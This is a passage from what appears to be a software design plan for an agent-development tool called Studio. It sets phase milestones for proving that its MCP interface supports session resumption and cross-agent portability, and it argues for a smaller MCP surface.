- **Phase 1** must prove session resumption via `project.state` alone — kill the Studio process mid-flow, restart, reconnect, verify the agent resumes correctly with one `project.state` read and no conversational memory. This is the "MCP is load-bearing" proof.
- **Phase 4** must prove cross-harness parity — a second agent completes the golden path with the exact same MCP tools and resources, no Studio code changes. This is the "MCP is portable" proof.
- **Phase 0 ADR** should formalize the distinction: **MCP is the authority and dynamic-context protocol; static framework content is delivered via `studio setup` as local artifacts; the MCP surface does not carry iteration.**

---

## The one-sentence summary

**MCP's value was never the development loop — it was always the authority transition and the dynamic context read, and after the change, that is exactly what it provides, plus the harness portability that makes the "agent-neutral" claim real; the 100+ round-trips per miniapp were overhead the plan was paying for coverage that the milestone gates already delivered, and removing them exposes a smaller, sharper, actually-secure MCP surface whose two remaining jobs (transition authority and resume-from-durable-state) are precisely the two jobs that cannot be moved to local files.**